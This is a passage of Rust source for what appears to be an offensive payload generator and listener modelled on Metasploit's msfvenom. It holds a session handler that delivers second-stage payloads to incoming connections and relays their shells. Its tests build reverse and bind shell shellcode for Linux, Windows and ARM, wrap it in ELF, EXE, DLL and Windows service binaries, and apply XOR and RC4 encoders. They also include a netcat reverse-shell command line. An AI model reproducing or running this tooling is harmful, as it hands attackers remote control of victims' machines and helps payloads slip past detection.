            eprintln!("[!] session setup failed: {e}");
            continue;
        }
        n += 1;
        let peer = stream
            .peer_addr()
            .map(|a| a.to_string())
            .unwrap_or_else(|_| "?".into());
        println!("[*] session {n} opened from {peer}");
        let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
        if let Some(stage) = stage {
            if let Err(e) = stream.write_all(stage).and_then(|_| stream.flush()) {
                eprintln!("[!] session {n}: sending stage failed: {e}");
                continue;
            }
            println!("[*] session {n}: sent {} byte stage", stage.len());
        }
        match stream.try_clone() {
            Ok(cloned) => *current.lock().unwrap() = Some(cloned),
            Err(e) => {
                eprintln!("[!] session {n}: {e}");
                continue;
            }
        }
        pump(stream);
        *current.lock().unwrap() = None;
        println!("[*] session {n} closed");
    }
    Ok(())
}

fn pump(mut stream: TcpStream) {
    let _ = stream.set_read_timeout(Some(Duration::from_millis(200)));
    let mut stdout = io::stdout();
    let mut buf = [0u8; 8192];
    loop {
        match stream.read(&mut buf) {
            Ok(0) => break,
            Ok(k) => {
                if stdout.write_all(&buf[..k]).and_then(|_| stdout.flush()).is_err() {
                    break;
                }
            }
            Err(e)
                if e.kind() == io::ErrorKind::WouldBlock
                    || e.kind() == io::ErrorKind::TimedOut => {}
            Err(_) => break,
        }
    }
    let _ = stream.shutdown(Shutdown::Both);
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn patches_linux_x64_reverse_tcp() {
        let sc = shellcode("linux/x64/shell_reverse_tcp", "10.1.2.3", 0x1a2b).unwrap();
        assert_eq!(sc.len(), 74);
        assert_eq!(&sc[18..20], &[0x1a, 0x2b]);
        assert_eq!(&sc[20..24], &[10, 1, 2, 3]);
    }

    #[test]
    fn patches_windows_reverse_tcps() {
        let sc = shellcode("windows/x64/shell_reverse_tcp", "192.168.1.9", 4444).unwrap();
        assert_eq!(sc.len(), 460);
        assert_eq!(&sc[232..234], &4444u16.to_be_bytes());
        assert_eq!(&sc[234..238], &[192, 168, 1, 9]);
        assert_eq!(&sc[422..426], &0x689f_64cdu32.to_le_bytes()); // EXITFUNC=process
        let sc = shellcode("windows/shell_reverse_tcp", "192.168.1.9", 4444).unwrap();
        assert_eq!(sc.len(), 324);
        assert_eq!(&sc[197..199], &4444u16.to_be_bytes());
        assert_eq!(&sc[190..194], &[192, 168, 1, 9]);
        assert_eq!(&sc[294..298], &0x689f_64cdu32.to_le_bytes());
    }

    #[test]
    fn patches_bind_ports_and_exitfunc() {
        for (name, off, len, exit) in [
            ("linux/x64/shell_bind_tcp", 20, 86, 0),
            ("linux/x86/shell_bind_tcp", 21, 78, 0),
            ("windows/x64/shell_bind_tcp", 232, 505, 467),
            ("windows/shell_bind_tcp", 192, 328, 298),
        ] {
            let sc = shellcode(name, "ignored", 31337).unwrap();
            assert_eq!(sc.len(), len, "{name}");
            assert_eq!(&sc[off..off + 2], &31337u16.to_be_bytes(), "{name}");
            if exit > 0 {
                assert_eq!(&sc[exit..exit + 4], &0x689f_64cdu32.to_le_bytes(), "{name}");
            }
        }
    }

    #[test]
    fn exitfunc_variants_match_oracle_hashes() {
        for (name, xpfw) in [
            ("windows/shell_reverse_tcp", false),
            ("windows/shell_bind_tcp_xpfw", true),
        ] {
            for (func, hash) in [
                ("process", if xpfw { 0x73e2_d87eu32 } else { 0x689f_64cdu32 }),
                ("thread", if xpfw { 0x60e0_ceef } else { 0xf031_db9bu32 }),
                ("seh", if xpfw { 0x5f04_8af0 } else { 0x1d39_9cd0u32 }),
                ("none", 0xf8e8_d42eu32),
            ] {
                let sc = shellcode_with(
                    name,
                    &Options {
                        lhost: "127.0.0.1".into(),
                        lport: 4444,
                        exitfunc: Some(func.into()),
                        ..Options::default()
                    },
                )
                .unwrap();
                let off = if xpfw { 517 } else { 294 };
                assert_eq!(&sc[off..off + 4], &hash.to_le_bytes(), "{name} {func}");
            }
        }
        let bad = shellcode_with(
            "windows/shell_reverse_tcp",
            &Options {
                lhost: "127.0.0.1".into(),
                lport: 4444,
                exitfunc: Some("bogus".into()),
                ..Options::default()
            },
        );
        assert!(bad.is_err());
    }

    #[test]
    fn catalog_options_defaults_and_validation() {
        // CPORT-only payloads need no port and fall back to the module default.
        let sc = shellcode_with(
            "linux/x64/shell_find_port",
            &Options::default(),
        )
        .unwrap();
        assert_eq!(&sc[39..41], &36247u16.to_be_bytes());
        let sc = shellcode_with(
            "linux/x64/shell_find_port",
            &Options {
                lport: 1234,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[39..41], &1234u16.to_be_bytes());
        let sc = shellcode_with(
            "linux/x64/shell_find_port",
            &Options {
                cport: Some(2345),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[39..41], &2345u16.to_be_bytes());

        // SCOPEID defaults to 0; the oracle vectors override it to 7.
        let sc = shellcode_with(
            "linux/x64/shell_reverse_ipv6_tcp",
            &Options {
                lhost: "2001:db8::7".into(),
                lport: 4444,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[86..90], &0u32.to_le_bytes());
        let sc = shellcode_with(
            "linux/x64/shell_reverse_ipv6_tcp",
            &Options {
                lhost: "2001:db8::7".into(),
                lport: 4444,
                scopeid: Some(7),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[86..90], &7u32.to_le_bytes());

        // SHELL / ARGV0 slots are 16-byte zero-padded fields.
        let sc = shellcode_with(
            "linux/armle/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[140..148], b"/bin/sh\0");
        assert_eq!(&sc[156..159], b"sh\0");
        let sc = shellcode_with(
            "linux/armle/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                shell: Some("/bin/bash".into()),
                argv0: Some("busybox".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[140..150], b"/bin/bash\0");
        assert_eq!(&sc[156..164], b"busybox\0");
        let too_long = shellcode_with(
            "linux/armle/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                shell: Some("x".repeat(16)),
                ..Options::default()
            },
        );
        assert!(too_long.is_err());

        // Text ShellPath defaults to upstream's /bin/sh.
        let sc = shellcode_with(
            "cmd/unix/reverse_netcat_gaping",
            &Options {
                lhost: "198.51.100.7".into(),
                lport: 45678,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(sc, b"nc 198.51.100.7 45678 -e /bin/sh");
        let sc = shellcode_with(
            "cmd/unix/reverse_netcat_gaping",
            &Options {
                lhost: "198.51.100.7".into(),
                lport: 45678,
                shellpath: Some("sh".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(sc, b"nc 198.51.100.7 45678 -e sh");

        // CMD is required when the module has no default, appended otherwise.
        assert!(shellcode_with("windows/x64/exec", &Options::default()).is_err());
        let sc = shellcode_with(
            "windows/x64/exec",
            &Options {
                cmd: Some("calc.exe".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert!(sc.ends_with(b"calc.exe\0"));
        assert!(shellcode_with("cmd/unix/generic", &Options::default()).is_err());
        assert_eq!(
            shellcode_with(
                "cmd/unix/generic",
                &Options {
                    cmd: Some("id".into()),
                    ..Options::default()
                }
            )
            .unwrap(),
            b"id"
        );

        // Options the payload does not read are rejected, never ignored.
        let unused = shellcode_with(
            "windows/x64/shell_reverse_tcp",
            &Options {
                lhost: "127.0.0.1".into(),
                lport: 4444,
                tag: Some("TAG".into()),
                ..Options::default()
            },
        );
        assert!(unused.is_err());
        assert!(shellcode_with(
            "osx/x64/shell_find_tag",
            &Options {
                cmd: Some("id".into()),
                ..Options::default()
            }
        )
        .is_err());
    }

    #[test]
    fn defaults_follow_platform() {
        assert_eq!(default_format("windows/x64/shell_reverse_tcp"), "exe");
        assert_eq!(default_format("windows/shell_reverse_tcp"), "raw");
        assert_eq!(default_format("linux/x64/shell_reverse_tcp"), "elf");
        let out = build("windows/shell_reverse_tcp", "127.0.0.1", 4444, None).unwrap();
        match out {
            Output::Binary(b) => assert_eq!(b.len(), 324),
            _ => panic!("binary expected"),
        }
        let out = build("linux/x64/shell_bind_tcp", "ignored", 4444, None).unwrap();
        match out {
            Output::Binary(b) => assert_eq!(&b[..4], b"\x7fELF"),
            _ => panic!("binary expected"),
        }
        assert!(run_handler("localhost", 4444).is_err());
        assert!(run_handler("192.168.1.300", 4444).is_err());
        assert!(run_handler("", 4444).is_err());
    }

    #[test]
    fn generates_linux_x86_reverse_tcp() {
        let sc = shellcode("linux/x86/shell_reverse_tcp", "10.0.0.5", 4444).unwrap();
        assert_eq!(&sc[..6], &[0x31, 0xdb, 0xf7, 0xe3, 0x53, 0x43]);
        assert_eq!(&sc[24..29], &[0x68, 10, 0, 0, 5]);
        assert_eq!(&sc[29..34], &[0x68, 0x02, 0x00, 0x11, 0x5c]);
        assert!(sc.windows(10).any(|w| w == b"\x68n/sh\x68//bi"));
        assert_eq!(&sc[sc.len() - 2..], &[0xcd, 0x80]);
        let custom = shellcode_with(
            "linux/x86/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                cmd: Some("id".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert!(custom.windows(5).any(|w| w == b"\x68//id"));
        assert!(!custom.windows(2).any(|w| w == b"/b"));
    }

    #[test]
    fn elf_format_patches_sizes() {
        let out = match build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(&out[..4], b"\x7fELF");
        assert_eq!(out.len(), 120 + 74);
        assert_eq!(u64::from_le_bytes(out[0x60..0x68].try_into().unwrap()), 194);
        assert_eq!(u64::from_le_bytes(out[0x68..0x70].try_into().unwrap()), 194);
        assert_eq!(u64::from_le_bytes(out[0x18..0x20].try_into().unwrap()), 0x400078);

        let out = match build("linux/x86/shell_bind_tcp", "127.0.0.1", 4444, Some("elf")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(out.len(), 84 + 78);
        assert_eq!(u32::from_le_bytes(out[0x44..0x48].try_into().unwrap()), 162);
        assert_eq!(u32::from_le_bytes(out[0x48..0x4c].try_into().unwrap()), 162);
        assert_eq!(u32::from_le_bytes(out[0x18..0x1c].try_into().unwrap()), 0x08048054);
    }

    #[test]
    fn exe_format_embeds_shellcode() {
        let sc = shellcode("windows/x64/shell_reverse_tcp", "10.0.0.5", 4444).unwrap();
        let out = match build("windows/x64/shell_reverse_tcp", "10.0.0.5", 4444, Some("exe")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(&out[..2], b"MZ");
        assert_eq!(out.len(), STUB_X64.len());
        let pos = out.windows(2).position(|w| w == [0xfc, 0x48]).unwrap();
        assert_eq!(&out[pos..pos + sc.len()], &sc[..]);
        assert!(!out.windows(STUB_MARKER.len()).any(|w| w == STUB_MARKER));
    }

    #[test]
    fn text_formats_and_errors() {
        let out = build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("c")).unwrap();
        match out {
            Output::Text(t) => assert!(t.starts_with("unsigned char buf[] =") && t.contains("\\x6a\\x29")),
            _ => panic!("text expected"),
        }
        let out = build("windows/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("base64")).unwrap();
        match out {
            Output::Text(t) => assert!(!t.is_empty() && !t.contains('\n')),
            _ => panic!("text expected"),
        }
        let err = build("windows/x64/meterpreter_reverse_tcp", "127.0.0.1", 4444, None)
            .err()
            .unwrap()
            .to_string();
        assert!(err.contains("unsupported payload") && err.contains("meterpreter"));
        assert!(build("linux/x64/shell_reverse_tcp", "example.com", 4444, None).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 0, None).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("nope")).is_err());
        assert!(build("windows/shell_reverse_tcp", "127.0.0.1", 4444, Some("exe")).is_ok());
        assert!(build("windows/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).is_err());
        assert!(build("linux/armle/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).is_err());
    }

    fn pe_machine(bytes: &[u8]) -> u16 {
        let pe = u32::from_le_bytes(bytes[0x3c..0x40].try_into().unwrap()) as usize;
        u16::from_le_bytes(bytes[pe + 4..pe + 6].try_into().unwrap())
    }

    fn pe_dll(bytes: &[u8]) -> bool {
        let pe = u32::from_le_bytes(bytes[0x3c..0x40].try_into().unwrap()) as usize;
        let ch = u16::from_le_bytes(bytes[pe + 22..pe + 24].try_into().unwrap());
        ch & 0x2000 != 0
    }

    #[test]
    fn windows_pe_formats_cover_x86_and_x64() {
        for (payload, machine, stub) in [
            ("windows/x64/shell_reverse_tcp", 0x8664u16, STUB_X64.len()),
            ("windows/shell_reverse_tcp", 0x014c, STUB_X86.len()),
        ] {
            let sc = shellcode(payload, "10.0.0.5", 4444).unwrap();
            let exe = match build(payload, "10.0.0.5", 4444, Some("exe")).unwrap() {
                Output::Binary(b) => b,
                _ => panic!("binary expected"),
            };
            assert_eq!(&exe[..2], b"MZ");
            assert_eq!(pe_machine(&exe), machine, "{payload}");
            assert_eq!(exe.len(), stub);
            assert!(exe.windows(sc.len()).any(|w| w == sc.as_slice()));
            assert!(!exe.windows(STUB_MARKER.len()).any(|w| w == STUB_MARKER));

            let dll = match build(payload, "10.0.0.5", 4444, Some("dll")).unwrap() {
                Output::Binary(b) => b,
                _ => panic!("binary expected"),
            };
            assert_eq!(pe_machine(&dll), machine, "{payload} dll");
            assert!(pe_dll(&dll), "{payload} dll flag");
            assert!(dll.windows(sc.len()).any(|w| w == sc.as_slice()));
            assert!(!dll.windows(STUB_MARKER.len()).any(|w| w == STUB_MARKER));

            let svc = match build(payload, "10.0.0.5", 4444, Some("exe-service")).unwrap() {
                Output::Binary(b) => b,
                _ => panic!("binary expected"),
            };
            assert_eq!(pe_machine(&svc), machine, "{payload} service");
            assert!(!pe_dll(&svc));
            assert!(svc.windows(sc.len()).any(|w| w == sc.as_slice()));
            assert!(!svc.windows(STUB_MARKER.len()).any(|w| w == STUB_MARKER));
            assert!(svc.windows(14).any(|w| w == b"RedHawkService"));
        }
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("dll")).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("exe-service")).is_err());
    }

    #[test]
    fn staged_linux_shell_stagers_match_metasploit_layout() {
        let x64 = shellcode("linux/x64/shell/reverse_tcp", "1.2.3.4", 4444).unwrap();
        assert_eq!(x64.len(), 130);
        assert_eq!(&x64[56..58], &4444u16.to_be_bytes());
        assert_eq!(&x64[58..62], &[1, 2, 3, 4]);
        let x86 = shellcode("linux/x86/shell/reverse_tcp", "5.6.7.8", 5555).unwrap();
        assert_eq!(x86.len(), 123);
        assert_eq!(&x86[28..30], &5555u16.to_be_bytes());
        assert_eq!(&x86[21..25], &[5, 6, 7, 8]);
        assert!(is_supported("linux/x64/shell/reverse_tcp"));
        assert!(requires_host("linux/x64/shell/reverse_tcp"));
        assert!(requires_port("linux/x64/shell/reverse_tcp"));
        assert_eq!(default_format("linux/x64/shell/reverse_tcp"), "elf");
        assert_eq!(stage_for("linux/x64/shell/reverse_tcp").unwrap().unwrap().len(), 38);
        assert_eq!(stage_for("linux/x86/shell/reverse_tcp").unwrap().unwrap().len(), 36);
        assert!(stage_for("linux/x64/shell_reverse_tcp").unwrap().is_none());
        assert!(stage_for("nope").is_err());
        let elf = match build("linux/x64/shell/reverse_tcp", "1.2.3.4", 4444, Some("elf")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(&elf[..4], b"\x7fELF");
        assert_eq!(elf.len(), TPL_ELF_X64.len() + 130);
        assert!(build("linux/x64/shell/reverse_tcp", "1.2.3.4", 4444, Some("exe")).is_err());
        let bad = build_with(
            "linux/x64/shell/reverse_tcp",
            &Options {
                lhost: "1.2.3.4".into(),
                lport: 4444,
                cmd: Some("id".into()),
                ..Options::default()
            },
            Some("raw"),
        );
        assert!(bad.is_err());
    }

    #[test]
    fn encoders_transform_raw_and_text_only() {
        let plain = shellcode("linux/x64/shell_reverse_tcp", "1.2.3.4", 4444).unwrap();
        let xor = |key: &str| -> Vec<u8> {
            match build_with(
                "linux/x64/shell_reverse_tcp",
                &Options {
                    lhost: "1.2.3.4".into(),
                    lport: 4444,
                    encoder: Some(key.into()),
                    ..Options::default()
                },
                Some("raw"),
            )
            .unwrap()
            {
                Output::Binary(b) => b,
                _ => panic!("binary expected"),
            }
        };
        let x = xor("xor:0x41");
        assert_eq!(x.len(), plain.len());
        assert_eq!(x[0], plain[0] ^ 0x41);
        assert_ne!(x, plain);

        // RC4 known-answer vector: key "Key", plaintext "Plaintext".
        assert_eq!(
            rc4(b"Key", b"Plaintext"),
            vec![0xbb, 0xf3, 0x16, 0xe8, 0xd9, 0x40, 0xaf, 0x0a, 0xd3]
        );
        let text = match build_with(
            "linux/x64/shell_reverse_tcp",
            &Options {
                lhost: "1.2.3.4".into(),
                lport: 4444,
                encoder: Some("rc4:secret".into()),
                ..Options::default()
            },
            Some("hex"),
        )
        .unwrap()
        {
            Output::Text(t) => t,
            _ => panic!("text expected"),
        };
        assert_eq!(text.len(), plain.len() * 2);
        for bad in ["xor:256", "xor:zz", "rc4:", "bogus:1", "xor"] {
            let res = build_with(
                "linux/x64/shell_reverse_tcp",
                &Options {
                    lhost: "1.2.3.4".into(),
                    lport: 4444,
                    encoder: Some(bad.into()),
                    ..Options::default()
                },
                Some("raw"),
            );
            assert!(res.is_err(), "{bad}");
        }
        for fmt in ["elf", "exe", "dll", "exe-service"] {
            let payload = if fmt == "elf" {
                "linux/x64/shell_reverse_tcp"
            } else {
                "windows/x64/shell_reverse_tcp"
            };
            let res = build_with(
                payload,
                &Options {
                    lhost: "1.2.3.4".into(),
                    lport: 4444,
                    encoder: Some("xor:1".into()),
                    ..Options::default()
                },
                Some(fmt),
            );
            assert!(res.is_err(), "{fmt}");
        }
    }
}
